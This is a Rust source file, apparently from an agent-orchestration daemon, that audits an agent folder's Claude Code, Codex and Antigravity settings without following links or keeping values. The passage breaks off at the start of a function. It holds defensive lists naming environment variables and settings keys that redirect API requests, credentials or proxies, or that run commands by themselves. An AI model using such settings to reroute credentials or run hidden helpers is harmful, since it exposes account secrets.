//! What an agent's own folder's settings bring that runs as the account, read on its start's
//! path before its harness runs (ARMADA-HOST-21): its start's line
//! ([`olo_armada_proto::FolderBrings`]). Only the agent's own folder, never a parent's; and,
//! Codex's, the account's own hooks and plugins in its home. Nothing is run or expanded, and
//! nothing is written. Each file is read whole only where it is a regular file of at most
//! [`FILE_MAX`], opened without blocking and checked once open (a FIFO or a device can't
//! hold a start), each folder opened from the one above it with no link followed. What is
//! shown is cut and cleaned ([`program_word`], [`name_shown`], [`host_of`]); each entry read
//! goes whole into a hash ([`olo_armada_proto::FolderBrings::hash`]), and nothing else of it
//! is kept.

use olo_armada_proto::{Brought, BroughtKind as K, CliKind, FolderBrings, Unread, UnreadWhy, Whose};
use olo_armada_pty::PtyError;
use serde_json::Value;
use sha2::{Digest, Sha256};
use std::cell::{Cell, RefCell};
use std::collections::HashMap;
use std::ffi::{CString, OsStr, OsString};
use std::io::Read;
use std::os::fd::{AsRawFd, FromRawFd, OwnedFd};
use std::os::unix::ffi::{OsStrExt, OsStringExt};
use std::path::{Path, PathBuf};

/// The most of a settings file that is read: one larger is "too large; not read".
pub const FILE_MAX: u64 = 256 * 1024;
/// The most plugin folders looked into (Antigravity's `.agents/plugins/*/`).
pub const PLUGIN_FOLDERS_MAX: usize = 20;
/// The most entries kept (and the most of a folder's files counted).
pub const ENTRIES_MAX: usize = 200;
/// How much of a program's first word, or a path, is shown.
const PROGRAM_MAX: usize = 60;
/// How much of a name (a server's, a plugin's, a variable's) is shown.
const NAME_MAX: usize = 40;

/// Environment variables that change where a harness signs in or sends its requests: said
/// apart from the rest.
const PROVIDER_ENV: &[&str] = &[
    "ANTHROPIC_BASE_URL",
    "ANTHROPIC_API_KEY",
    "ANTHROPIC_AUTH_TOKEN",
    "ANTHROPIC_CUSTOM_HEADERS",
    "ANTHROPIC_BEDROCK_BASE_URL",
    "ANTHROPIC_VERTEX_BASE_URL",
    "CLAUDE_CODE_USE_BEDROCK",
    "CLAUDE_CODE_USE_VERTEX",
    "CLAUDE_CODE_API_KEY_HELPER_TTL_MS",
    "OPENAI_BASE_URL",
    "OPENAI_API_KEY",
    "HTTP_PROXY",
    "HTTPS_PROXY",
    "ALL_PROXY",
    "http_proxy",
    "https_proxy",
    "NODE_EXTRA_CA_CERTS",
    "SSL_CERT_FILE",
];

/// Claude Code's settings that run a command of themselves, by their key (a status line's
/// and a file suggestion's are tables whose `command` runs).
const CLAUDE_HELPERS: &[&str] = &["apiKeyHelper", "awsAuthRefresh", "awsCredentialExport", "gcpAuthRefresh", "otelHeadersHelper"];
const CLAUDE_COMMAND_TABLES: &[&str] = &["statusLine", "subagentStatusLine", "fileSuggestion"];

/// A file or folder itself, whatever its name: its device, its number there, and when it was
/// made, where its file system says (a number is given again once what had it is gone).
struct Id {
    device: (u32, u32),
    number: u64,
    made: Option<(i64, u32)>,
}

impl PartialEq for Id {
    fn eq(&self, other: &Id) -> bool {
        // (A file system can say when at one time and not at another.)
        let made = self.made.zip(other.made).is_none_or(|(one, other)| one == other);
        (self.device, self.number) == (other.device, other.number) && made
    }
}

/// What a step of a path led to: where a link leads, or what is there.
#[derive(PartialEq)]
enum Step {
    Link(PathBuf),
    There(Id),
}

/// The steps of a path, by the name each has with no link on the way.
#[derive(Default)]
struct Steps(HashMap<PathBuf, Step>);

impl Steps {
    fn get(&self, full: &Path) -> Option<&Step> {
        #[cfg(test)]
        tests::sought(full);
        self.0.get(full)
    }
}

/// A step as it is looked up, what is there held open.
enum Found {
    Link(PathBuf),
    There(OwnedFd),
}

impl Found {
    fn step(&self) -> std::io::Result<Step> {
        Ok(match self {
            Found::Link(target) => Step::Link(target.clone()),
            Found::There(there) => Step::There(id_of(there)?),
        })
    }
}

/// Where a path has come to: its name with no link on the way, how many it went by, and what
/// is there, held open, or nothing where that name is a known one ([`Held::reach`] opens it).
struct Spot {
    full: PathBuf,
    links: usize,
    there: Option<OwnedFd>,
}

/// The most links the kernel follows for one path.
const LINKS_MAX: usize = 40;

/// What `name` is in folder `dir`, as the kernel finds it, with no link followed.
fn look(dir: &OwnedFd, name: &OsStr) -> std::io::Result<Found> {
    // (As a folder first: one that is mounted as it is entered is mounted by that.)
    let there = match open_at(dir, name, libc::O_PATH | libc::O_DIRECTORY) {
        Err(e) if e.raw_os_error() == Some(libc::ENOTDIR) => open_at(dir, name, libc::O_PATH)?,
        folder => return folder.map(Found::There),
    };
    let mut target = vec![0; libc::PATH_MAX as usize];
    // SAFETY: a descriptor we hold, no name (so what it is of), and a buffer of ours, its length.
    let length = unsafe { libc::readlinkat(there.as_raw_fd(), c"".as_ptr(), target.as_mut_ptr().cast(), target.len()) };
    if let Ok(length) = usize::try_from(length) {
        target.truncate(length);
        return Ok(Found::Link(OsString::from_vec(target).into()));
    }
    match std::io::Error::last_os_error() {
        // (No link.)
        e if matches!(e.raw_os_error(), Some(libc::ENOENT | libc::EINVAL)) => Ok(Found::There(there)),
        e => Err(e),
    }
}

/// What a path led to for a start, held open. A path from there goes on as the kernel's would.
pub struct Place {
    /// Its name with no link on the way, and how many the path went by.
    full: PathBuf,
    links: usize,
    pub there: OwnedFd,
}

/// Takes `spot` where `path` leads (from there, where it is relative), as the kernel does: each
/// step looked up in what the one before it led to, and told to `seen`. A step in `known` leads
/// where it did then, whatever has its name by now, and is opened by `reach` only where
/// something else is to be looked up in it: no more than two are open at once. Where it fails,
/// `spot` is as far as it came.
fn follow(spot: &mut Spot, path: &Path, known: &Steps, reach: impl Fn(&Path) -> std::io::Result<OwnedFd>, mut seen: impl FnMut(&Path, &Found) -> std::io::Result<()>) -> std::io::Result<()> {
    // (The last first. An end in `/` or `/.` asks for a folder, and is no component.)
    let parts = |path: &Path| {
        let folder = [&b"/"[..], b"/."].iter().any(|end| path.as_os_str().as_bytes().strip_suffix(*end).is_some_and(|rest| !rest.is_empty()));
        folder.then(|| OsString::from(".")).into_iter().chain(path.components().rev().map(|part| part.as_os_str().to_owned())).collect::<Vec<_>>()
    };
    let mut left = parts(path);
    while let Some(part) = left.pop() {
        let mut full = spot.full.clone();
        let named = part != "." && part != "..";
        if named {
            full.push(&part);
        } else if part == ".." {
            full.pop();
        }
        let target = match known.get(&full) {
            Some(step) => {
                // (`.` and `..` of what was looked up here are asked of the kernel all the
                // same: a file has neither.)
                if !named && let Some(there) = &spot.there {
                    look(there, &part)?;
                }
                match step {
                    Step::Link(target) => target.clone(),
                    Step::There(_) => {
                        (spot.full, spot.there) = (full, None);
                        continue;
                    }
                }
            }
            None => {
                let dir = match &mut spot.there {
                    Some(there) => there,
                    none => none.insert(reach(&spot.full)?),
                };
                let found = look(dir, &part)?;
                seen(&full, &found)?;
                match found {
                    Found::Link(target) => target,
                    Found::There(there) => {
                        (spot.full, spot.there) = (full, Some(there));
                        continue;
                    }
                }
            }
        };
        if spot.links == LINKS_MAX {
            return Err(std::io::Error::from_raw_os_error(libc::ELOOP));
        }
        spot.links += 1;
        left.extend(parts(&target));
    }
    Ok(())
}

/// Refuses a path the kernel would, for its length alone.
pub fn fits(path: &Path) -> std::io::Result<()> {
    if path.as_os_str().len() < libc::PATH_MAX as usize { Ok(()) } else { Err(std::io::Error::from_raw_os_error(libc::ENAMETOOLONG)) }
}

/// The name of what `fd` is of, for as long as it is open: that itself, wherever it is by then.
pub fn by_fd(fd: &OwnedFd) -> PathBuf {
    format!("/proc/self/fd/{}", fd.as_raw_fd()).into()
}

/// A config may be a link. Open its target without waiting for a
/// pipe writer, then check the file we actually got.
pub(crate) fn config_text(path: &Path) -> std::io::Result<String> {
    use std::os::unix::fs::OpenOptionsExt as _;
    let file = std::fs::OpenOptions::new().read(true).custom_flags(libc::O_NONBLOCK | libc::O_NOCTTY).open(path)?;
    let metadata = file.metadata()?;
    if !metadata.is_file() {
        return Err(std::io::ErrorKind::InvalidInput.into());
    }
    let size = metadata.len();
    let text = std::io::read_to_string(file.take(size.saturating_add(1)))?;
    if text.len() as u64 != size {
        return Err(std::io::ErrorKind::InvalidData.into());
    }
    Ok(text)
}

/// What `fd` is of, as the kernel has it already. (Its mount isn't asked again: that can take
/// long, and by then the name it was found by can be another's.)
fn id_of(fd: &OwnedFd) -> std::io::Result<Id> {
    // SAFETY: plain numbers, for which zeroes stand.
    let mut of: libc::statx = unsafe { std::mem::zeroed() };
    // SAFETY: a descriptor we hold, no name (so what it is of), and a struct of ours.
    let asked = unsafe { libc::statx(fd.as_raw_fd(), c"".as_ptr(), libc::AT_EMPTY_PATH | libc::AT_STATX_DONT_SYNC, libc::STATX_INO | libc::STATX_BTIME, &mut of) };
    if asked < 0 {
        return Err(std::io::Error::last_os_error());
    }
    let made = (of.stx_mask & libc::STATX_BTIME != 0).then_some((of.stx_btime.tv_sec, of.stx_btime.tv_nsec));
    Ok(Id { device: (of.stx_dev_major, of.stx_dev_minor), number: of.stx_ino, made })
}

/// The folder `path` leads to, by whatever links.
fn folder(path: &Path) -> Result<OwnedFd, PtyError> {
    #[cfg(test)]
    tests::asked(path.as_os_str());
    olo_armada_pty::open_folder(path)
}

fn replaced() -> std::io::Error {
    std::io::Error::other("another folder took its place during the start, so start it again")
}

/// Whose a path is, which says where one that isn't whole is from.
#[derive(Clone, Copy, PartialEq)]
pub enum By {
    /// The daemon's, from its own folder: the agent's folder by the path its agent has, one
    /// above it by that path, or something in either. In the agent's, it goes on from the
    /// folder held, as the run does, whatever the way there.
    Daemon,
    /// The run's own, as it is given it, from the agent's folder.
    Run,
}

/// An agent's folder, opened before its start waits for anything, with what every step on the
/// way to it was. What the start reads is found from there, whatever those names lead to by
/// then: another folder put there for a moment had its settings read for this one's run.
/// Only two folders are kept open, however deep it is.
pub struct Held {
    /// Its path, as its agent has it.
    path: PathBuf,
    pub folder: OwnedFd,
    /// Its name with no link on the way, and the steps to it, with those to the daemon's own
    /// folder where its path is one from there.
    full: PathBuf,
    steps: Steps,
    /// Its path's own turns, from the daemon's folder where it is one from there.
    turns: Vec<Turn>,
    /// The folder on the way found again last, by its name: the next is often that, or the
    /// one above it.
    last: RefCell<Option<(PathBuf, OwnedFd)>>,
    /// A folder on the way was not to be found again, so what is in it wasn't read.
    lost: Cell<bool>,
}

/// Where the path to an agent's folder leaves the folders' own names: at its beginning, and at
/// each link or `..` in it. Between two of these, each name is in the folder before it.
struct Turn {
    /// The path so far.
    path: PathBuf,
    /// The name of where that leads, with no link on the way, and how many it went by.
    full: PathBuf,
    links: usize,
}

impl Turn {
    /// The rest of `path`, where that goes by this turn.
    fn rest<'a>(&self, path: &'a Path) -> Option<&'a Path> {
        #[cfg(test)]
        tests::compared(&self.path);
        path.strip_prefix(&self.path).ok()
    }
}

/// `why` as said of the agent's folder, whichever was asked for.
fn of(path: &Path, why: PtyError) -> PtyError {
    match why {
        PtyError::Folder { error, .. } => PtyError::Folder { folder: path.to_owned(), error },
        why => why,
    }
}

/// Goes to `path` step by step, each looked up in the folder the one before it led to and told
/// to `seen`: where it ends, and its turns.
fn walk(path: &Path, mut seen: impl FnMut(&Path, &Found) -> std::io::Result<()>) -> Result<(Spot, Vec<Turn>), PtyError> {
    let refused = |error| PtyError::Folder { folder: path.to_owned(), error };
    let at = |full: PathBuf, there| Spot { full, links: 0, there: Some(there) };
    let mut on = |mut spot, path: &Path| follow(&mut spot, path, &Steps::default(), |_| Err(replaced()), &mut seen).map(|()| spot).map_err(refused);
    let mut spot = at("/".into(), folder(Path::new("/"))?);
    if path.is_relative() {
        // (The folders above the daemon's own too, by which a path up from it, or an absolute
        // one, leads there. Their name can be longer than any path may be.)
        let there = folder(Path::new("."))?;
        let from = std::env::current_dir().map_err(refused)?;
        on(spot, &from)?;
        // (`.` is told as the rest are: what was found by its name must be that.)
        spot = on(at(from, there), Path::new("."))?;
    }
    let mut so_far = PathBuf::new();
    let mut turns = vec![Turn { path: so_far.clone(), full: spot.full.clone(), links: 0 }];
    for name in path.components() {
        so_far.push(name);
        let straight = spot.full.join(name);
        spot = on(spot, name.as_ref())?;
        if spot.full != straight {
            turns.push(Turn { path: so_far.clone(), full: spot.full.clone(), links: spot.links });
        }
    }
    Ok((spot, turns))
}

impl Held {
    pub fn open(path: &Path) -> Result<Held, PtyError> {
        let refused = |error| PtyError::Folder { folder: path.to_owned(), error };
        fits(path).map_err(refused)?;
        let mut steps = Steps::default();
        let (Spot { full, there, .. }, turns) = walk(path, |full, found| {
            let step = found.step()?;
            if steps.get(full).is_some_and(|before| *before != step) {
                return Err(replaced());
            }
            steps.0.insert(full.to_owned(), step);
            Ok(())
        })
        .map_err(|why| of(path, why))?;
        let there = there.ok_or_else(|| refused(replaced()))?;
        let folder = folder(&by_fd(&there)).map_err(|why| of(path, why))?;
        Ok(Held { path: path.to_owned(), folder, full, steps, turns, last: RefCell::new(None), lost: Cell::new(false) })
    }

    /// Refuses the start where its path, gone to again, isn't the same at every step: gone,
    /// another folder in the place of its own or of one on the way, or its own moved into
    /// another. Its harness is told to trust the folder by that path and its run's record
    /// names it so, and by a path from there, or up from it (`../codex-home`), its run would
    /// find other settings than were read here. (What is put above it once that step was
    /// looked at isn't seen: until its run is in it, nothing holds a folder in its place.)
    pub fn in_place(&self) -> Result<(), PtyError> {
        self.lost()?;
        // Whether the last look was up, or at where it was already.
        let again = |path: &Path| {
            let (mut before, mut up) = (PathBuf::new(), false);
            let seen = |full: &Path, found: &Found| {
                if self.steps.get(full) != Some(&found.step()?) {
                    return Err(replaced());
                }
                up = before.starts_with(full);
                before = full.to_owned();
                Ok(())
            };
            walk(path, seen).map_err(|why| of(&self.path, why)).map(|_| up)
        };
        // (The last look of all is for the folder's own name in the one it was in, no link
        // followed: a link to it left there is another place, for a path up from it.)
        if again(&self.path)? {
            again(&self.full)?;
        }
        Ok(())
    }

    /// Refuses the start where a folder on the way wasn't to be found again.
    pub fn lost(&self) -> Result<(), PtyError> {
        if self.lost.get() { Err(self.replaced()) } else { Ok(()) }
    }

    fn replaced(&self) -> PtyError {
        PtyError::Folder { folder: self.path.clone(), error: replaced() }
    }

    /// The path it was opened by.
    pub fn path(&self) -> &Path {
        &self.path
    }

    /// A saved relative folder's ancestors end at the daemon's folder.
    /// Continue a project search above the same folder the start held.
    pub(crate) fn above_daemon(&self) -> Option<&Path> {
        self.turns.first().filter(|_| self.path.is_relative())?.full.parent()
    }

    /// Whether `there` is what had the name `full` on the way.
    fn is(&self, full: &Path, there: &OwnedFd) -> bool {
        id_of(there).is_ok_and(|id| self.steps.get(full) == Some(&Step::There(id)))
    }

    /// The folder on the way whose name was `full`, by what it was: up from the one found
    /// last where that is right in it, else by its name, else up from the agent's own. For a
    /// path of the run's by its name first: the agent's folder can be on a mount that doesn't
    /// answer, and such a path have nothing to do with it. A start that can't find it again
    /// is refused.
    fn reach(&self, by: By, full: &Path) -> std::io::Result<OwnedFd> {
        if self.lost.get() {
            return Err(replaced());
        }
        let mut last = self.last.borrow_mut();
        let own = (&self.full, &self.folder);
        let before = last.as_ref().map_or(own, |(name, there)| (name, there));
        if let Some((_, there)) = [own, before].into_iter().find(|(name, _)| *name == full) {
            return there.try_clone();
        }
        let found = |there: &OwnedFd| self.is(full, there);
        let through = |from: &OwnedFd, names: &mut dyn Iterator<Item = &OsStr>| {
            let mut there = from.try_clone().ok()?;
            for name in names {
                there = open_at(&there, name, libc::O_PATH | libc::O_DIRECTORY).ok()?;
            }
            Some(there).filter(found)
        };
        let up = |(name, there): (&PathBuf, &OwnedFd)| through(there, &mut name.strip_prefix(full).ok()?.iter().map(|_| OsStr::new("..")));
        let below = Some(before).filter(|(name, _)| by == By::Daemon && name.parent() == Some(full));
        let there = below.and_then(up).or_else(|| folder(full).ok().filter(found)).or_else(|| up(own));
        // (Its name can be longer than any path may be: from `/`, one step at a time.)
        let Some(there) = there.or_else(|| through(&self.folder, &mut full.iter())) else {
            self.lost.set(true);
            return Err(replaced());
        };
        *last = Some((full.to_owned(), there.try_clone()?));
        Ok(there)
    }

    /// What `path` leads to for this start, by whatever links.
    fn at(&self, by: By, path: &Path) -> std::io::Result<Place> {
        let own = match by {
            By::Daemon => path.strip_prefix(&self.path).ok(),
            By::Run => Some(path).filter(|path| path.is_relative()),
        };
        fits(own.unwrap_or(path))?;
        // (Any other goes on from the last turn of the agent's own path that it goes by too: a
        // path that goes by one goes by each before it.)
        let turn = || {
            let shared = self.turns.partition_point(|turn| turn.rest(path).is_some());
            let turn = self.turns.get(shared.checked_sub(1)?)?;
            Some((&turn.full, turn.links, turn.rest(path)?))
        };
        let (from, links, path) = own.map(|path| (&self.full, 0, path)).or_else(turn).ok_or_else(replaced)?;
        // (And from the last folder in it that is known by that name, as all above it are.)
        let path = from.join(path);
        let known = path.ancestors().find(|name| matches!(self.steps.get(name), Some(Step::There(_)))).ok_or_else(replaced)?;
        let rest = &path.as_os_str().as_bytes()[known.as_os_str().len()..];
        let rest = Path::new(OsStr::from_bytes(&rest[rest.iter().take_while(|byte| **byte == b'/').count()..]));
        self.on(by, &mut Spot { full: known.to_owned(), links, there: None }, rest)
    }

    /// What `path` leads to from `spot`.
    fn on(&self, by: By, spot: &mut Spot, path: &Path) -> std::io::Result<Place> {
        follow(spot, path, &self.steps, |full| self.reach(by, full), |_, _| Ok(()))?;
        let there = spot.there.take().map_or_else(|| self.reach(by, &spot.full), Ok)?;
        Ok(Place { full: spot.full.clone(), links: spot.links, there })
    }

    pub fn read_to_string(&self, by: By, path: &Path) -> std::io::Result<String> {
        let file = self.at(by, path)?;
        config_text(&by_fd(&file.there))
    }

    pub fn is_file(&self, by: By, path: &Path) -> bool {
        self.at(by, path).is_ok_and(|file| by_fd(&file.there).is_file())
    }

    /// What `path` leads to: none where nothing is there.
    pub fn find(&self, by: By, path: &Path) -> std::io::Result<Option<Place>> {
        if_there(self.at(by, path))
    }

    /// Whether anything has `name` in `place`, be it a link, wherever that leads. What was on
    /// the way to the agent's folder is there, whatever has become of it since.
    pub fn has(&self, place: &Place, name: &str) -> std::io::Result<bool> {
        if self.steps.get(&place.full.join(name)).is_some() {
            return Ok(true);
        }
        match open_at(&place.there, name, libc::O_PATH) {
            Err(e) if e.kind() == std::io::ErrorKind::NotFound => {
                // A bind mount can give the same folder another path.
                // A name we passed on the way in still counts there.
                let here = id_of(&place.there)?;
                Ok(self.steps.0.keys().any(|path| path.file_name().is_some_and(|part| part == name) && matches!(path.parent().and_then(|p| self.steps.get(p)), Some(Step::There(id)) if id == &here)))
            }
            found => found.map(|_| true),
        }
    }

    /// What `path` leads to from `place`, whatever has the name of that by now, and whether it
    /// goes by a link, also where nothing is there. Each name is looked up once for both.
    pub fn find_from(&self, by: By, place: &Place, path: &Path) -> std::io::Result<(Option<Place>, bool)> {
        let mut spot = Spot { full: place.full.clone(), links: place.links, there: Some(place.there.try_clone()?) };
        let found = if_there(self.on(by, &mut spot, path))?;
        Ok((found, spot.links > place.links))
    }
}

fn if_there(found: std::io::Result<Place>) -> std::io::Result<Option<Place>> {
    match found {
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(None),
        found => found.map(Some),
    }
}

/// What is read for one start.
pub struct Reading<'a> {
    pub cli: CliKind,
    /// The agent's own folder.
    pub cwd: &'a Held,
    /// The account's home.
    pub home: &'a Path,
    /// Codex's home for this agent (its `CODEX_HOME`, else the account's `~/.codex`).
    pub codex_home: &'a Path,
    /// The same as its run is given it ([`By::Run`]).
    pub codex_in_run: &'a Path,
    /// Whether the account's connectors are given it (`account_mcp`): off, its start holds
    /// a folder's `.mcp.json` servers (Claude Code) and every plugin (Codex) off.
    pub connectors: bool,
}

/// Claude Code reads its proxy from user settings after the PTY starts.
/// Recognize the same pair as Token Manager's client repair. Only the
/// decision leaves this function, never the contents of the settings.
pub(crate) fn claude_pool_proxy(cwd: &Held, home: &Path, manifest: &olo_armada_proto::AgentManifest) -> bool {
    if manifest.cli != CliKind::Claude || manifest.policy.allow_token_pool {
        return false;
    }
    let given = |name: &str| manifest.env.get(name).filter(|_| !manifest.env_strip.iter().any(|key| key == name));
    if given("HTTPS_PROXY").is_some() || given("https_proxy").is_some() {
        return false;
    }
    let sources =
        manifest.flags.iter().enumerate().rev().find_map(|(i, flag)| if flag == "--setting-sources" { manifest.flags.get(i + 1).map(String::as_str) } else { flag.strip_prefix("--setting-sources=") });
    if sources.is_some_and(|list| !list.split(',').any(|name| name.trim() == "user")) {
        return false;
    }
    let dir = given("CLAUDE_CONFIG_DIR").filter(|v| !v.is_empty()).map_or_else(|| home.join(".claude"), PathBuf::from);
    let Ok(folder) = cwd.at(By::Run, &dir) else { return false };
    let Ok(Some(bytes)) = read_at(&folder.there, "settings.json") else { return false };
    let Ok(settings) = serde_json::from_slice::<Value>(&bytes) else { return false };
    let env = &settings["env"];
    env["HTTPS_PROXY"].as_str().and_then(|url| url.strip_prefix("http://127.0.0.1:")).is_some_and(|port| port.parse::<u16>().is_ok())
        && env["NODE_EXTRA_CA_CERTS"].as_str().is_some_and(|name| name.ends_with("/olo/pool-ca.pem"))
}

/// Codex reads its own .env after Armada has prepared the PTY. Match the
/// same unambiguous pair as Token Manager's repair for a paused Codex client.
/// The launch record needs only the result, never values from the file.
pub(crate) fn codex_pool_proxy(cwd: &Held, codex_home: &Path) -> bool {
    let Ok(folder) = cwd.at(By::Run, codex_home) else { return false };
    let Ok(Some(bytes)) = read_at(&folder.there, ".env") else { return false };
    let Ok(text) = std::str::from_utf8(&bytes) else { return false };
    let single = |name: &str| {
        let mut entries = text.lines().filter_map(|line| {
            let line = line.trim();
            let (key, value) = line.strip_prefix("export ").unwrap_or(line).split_once('=')?;
            (key.trim() == name).then(|| value.trim())
        });
        let value = entries.next()?;
        if entries.next().is_some() {
            return None;
        }
        Some(value.strip_prefix('"').and_then(|v| v.strip_suffix('"')).or_else(|| value.strip_prefix('\'').and_then(|v| v.strip_suffix('\''))).unwrap_or(value))
    };
    single("HTTPS_PROXY").and_then(|url| url.strip_prefix("http://127.0.0.1:")).is_some_and(|port| port.parse::<u16>().is_ok_and(|n| n != 0))
        && single("SSL_CERT_FILE").is_some_and(|path| path.ends_with("/olo/pool-ca-bundle.pem"))
}

/// What `r`'s folder's settings (and Codex's, the account's) bring.
pub fn read(r: &Reading<'_>) -> FolderBrings {
    let mut reader = Reader::default();
    if let Some(cwd) = open_top(&by_fd(&r.cwd.folder)) {
        match r.cli {
            CliKind::Claude => claude(&mut reader, &cwd, r.connectors),
            CliKind::Codex => codex_folder(&mut reader, &cwd, r.connectors),
            CliKind::Antigravity => antigravity(&mut reader, &cwd),
            CliKind::Pi | CliKind::Command => {}
        }
    }
    if r.cli == CliKind::Codex {
        let label = if r.codex_home == r.home.join(".codex") { "~/.codex".to_owned() } else { name_shown(&r.codex_home.to_string_lossy(), PROGRAM_MAX) };
        if let Some(home) = r.cwd.at(By::Run, r.codex_in_run).ok().and_then(|home| open_top(&by_fd(&home.there))) {
            codex_account(&mut reader, &home, &label, r.connectors);
        }
    }
    reader.done()
}

#[derive(Default)]
struct Reader {
    out: FolderBrings,
    folder: Option<Sha256>,
    account: Option<Sha256>,
}

impl Reader {
    /// `item` kept (while there is room), and `whole` (the entry as read, values and all)
    /// put in its owner's hash, under its file and key.
    fn push(&mut self, item: Brought, key: &str, whole: &Value) {
        self.hash(item.whose, &item.file, key, whole);
        if self.out.items.len() < ENTRIES_MAX {
            self.out.items.push(item);
        }
    }

    fn hash(&mut self, whose: Whose, file: &str, key: &str, whole: &Value) {
        let h = match whose {
            Whose::Folder => self.folder.get_or_insert_with(Sha256::new),
            Whose::Account => self.account.get_or_insert_with(Sha256::new),
        };
        h.update(file.as_bytes());
        h.update([0]);
        h.update(key.as_bytes());
        h.update([0]);
        h.update(canonical(whole).as_bytes());
        h.update([0]);
    }

    fn unread(&mut self, whose: Whose, file: String, why: UnreadWhy, line: Option<u32>) {
        self.hash(whose, &file, "unread", &Value::String(format!("{why:?} {line:?}")));
        // (The account's unread files aren't the folder's to say.)
        if whose == Whose::Folder && self.out.unread.len() < ENTRIES_MAX {
            self.out.unread.push(Unread { file, why, line });
        }
    }

    /// `name` of folder `dir` (labelled `label` for what is said) read whole as JSON: none
    /// where it isn't there; said as unread where it can't be read.
    fn json(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Value> {
        let bytes = self.bytes(whose, dir, name, label)?;
        match serde_json::from_slice::<Value>(&bytes) {
            Ok(v) => Some(v),
            Err(e) => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotJson, u32::try_from(e.line()).ok().filter(|l| *l > 0));
                None
            }
        }
    }

    /// The same of TOML, as JSON.
    fn toml(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Value> {
        let bytes = self.bytes(whose, dir, name, label)?;
        let text = String::from_utf8_lossy(&bytes);
        match text.parse::<toml::Table>() {
            Ok(table) => serde_json::to_value(table).ok(),
            Err(e) => {
                let line = e.span().map(|s| text[..s.start.min(text.len())].matches('\n').count() as u32 + 1);
                self.unread(whose, label.to_owned(), UnreadWhy::NotToml, line);
                None
            }
        }
    }

    fn bytes(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<Vec<u8>> {
        match read_at(dir, name) {
            Ok(found) => found,
            Err(why) => {
                self.unread(whose, label.to_owned(), why, None);
                None
            }
        }
    }

    /// Folder `name` of `dir`, opened with no link followed: none where it isn't there;
    /// one that is a link or a file is said as unread.
    fn dir(&mut self, whose: Whose, dir: &OwnedFd, name: &str, label: &str) -> Option<OwnedFd> {
        match open_at(dir, name, libc::O_DIRECTORY) {
            Ok(fd) => Some(fd),
            Err(e) if e.raw_os_error() == Some(libc::ENOENT) => None,
            Err(_) => {
                self.unread(whose, label.to_owned(), UnreadWhy::NotAFile, None);
                None
            }
        }
    }

    fn done(self) -> FolderBrings {
        let hex = |h: Option<Sha256>| h.map(|h| h.finalize().iter().map(|b| format!("{b:02x}")).collect::<String>()).unwrap_or_default();
        FolderBrings { hash: hex(self.folder), account_hash: hex(self.account), ..self.out }
    }
}

/// `value` as JSON with each object's keys in order: what is hashed, the same whatever order
/// a file had them in.
fn canonical(value: &Value) -> String {
    match value {
        Value::Object(map) => {
            let mut keys: Vec<&String> = map.keys().collect();
            keys.sort();
            let inner: Vec<String> = keys.iter().map(|k| format!("{}:{}", Value::String((*k).clone()), canonical(&map[*k]))).collect();
            format!("{{{}}}", inner.join(","))
        }
        Value::Array(items) => format!("[{}]", items.iter().map(canonical).collect::<Vec<_>>().join(",")),
        other => other.to_string(),
    }
}

/// The agent's folder (or Codex's home) itself, as it is named: a folder.
fn open_top(path: &Path) -> Option<OwnedFd> {
    let c = CString::new(path.as_os_str().as_bytes()).ok()?;
    // SAFETY: a path we own, as a C string; the descriptor returned is ours alone.
    let fd = unsafe { libc::open(c.as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY | libc::O_CLOEXEC) };
    // SAFETY: a fresh descriptor, owned from here.
    (fd >= 0).then(|| unsafe { OwnedFd::from_raw_fd(fd) })
}

/// `name` in `dir`, opened with no link followed, without blocking, with `flags` besides.
fn open_at(dir: &OwnedFd, name: impl AsRef<OsStr>, flags: libc::c_int) -> std::io::Result<OwnedFd> {
    #[cfg(test)]
    tests::asked(name.as_ref());
    #[cfg(test)]
    tests::fails(name.as_ref())?;
    let c = CString::new(name.as_ref().as_bytes()).map_err(|_| std::io::Error::from_raw_os_error(libc::EINVAL))?;
    // SAFETY: a descriptor we hold and a name we own; the one returned is ours alone.
    let fd = unsafe { libc::openat(dir.as_raw_fd(), c.as_ptr(), libc::O_RDONLY | libc::O_NOFOLLOW | libc::O_NONBLOCK | libc::O_CLOEXEC | flags) };
    if fd < 0 {
        return Err(std::io::Error::last_os_error());
    }
    // SAFETY: a fresh descriptor, owned from here.
    Ok(unsafe { OwnedFd::from_raw_fd(fd) })
}

/// File `name` of `dir`, whole: none where it isn't there; why not where it can't be read (a
/// link, a FIFO, a device, a folder; one larger than [`FILE_MAX`]).
fn read_at(dir: &OwnedFd, name: &str) -> Result<Option<Vec<u8>>, UnreadWhy> {
    let fd = match open_at(dir, name, 0) {
        Ok(fd) => fd,
        Err(e) if e.raw_os_error() == Some(libc::ENOENT) => return Ok(None),
        Err(e) if e.raw_os_error() == Some(libc::ELOOP) => return Err(UnreadWhy::NotAFile),
        Err(_) => return Err(UnreadWhy::Unreadable),
    };
    let file = std::fs::File::from(fd);
    let meta = file.metadata().map_err(|_| UnreadWhy::Unreadable)?;
    if !meta.file_type().is_file() {
        return Err(UnreadWhy::NotAFile);
    }
    if meta.len() > FILE_MAX {
        return Err(UnreadWhy::TooLarge);
    }
    let mut bytes = Vec::with_capacity(meta.len() as usize);
    file.take(FILE_MAX + 1).read_to_end(&mut bytes).map_err(|_| UnreadWhy::Unreadable)?;
    if bytes.len() as u64 > FILE_MAX {
        return Err(UnreadWhy::TooLarge);
    }
    Ok(Some(bytes))
}

/// The names in folder `dir` (at most [`ENTRIES_MAX`] looked at), in order, of entries
/// `keep` takes by their type.
fn names_in(dir: &OwnedFd, keep: impl Fn(&std::fs::FileType) -> bool) -> Vec<String> {
    let Ok(entries) = std::fs::read_dir(format!("/proc/self/fd/{}", dir.as_raw_fd())) else { return Vec::new() };
    let mut names: Vec<String> = entries.take(ENTRIES_MAX).flatten().filter(|e| e.file_type().is_ok_and(|t| keep(&t))).map(|e| e.file_name().to_string_lossy().into_owned()).collect();
    names.sort();
    names
}

/// A command's program as it is shown: its first word after any leading assignments
/// (`TOKEN=… node x.js` is `node`), never the assignments; "a command" where that word isn't
/// a plain name or path (letters, digits, `. _ - / + @ ~`); cut.
pub fn program_word(command: &str) -> String {
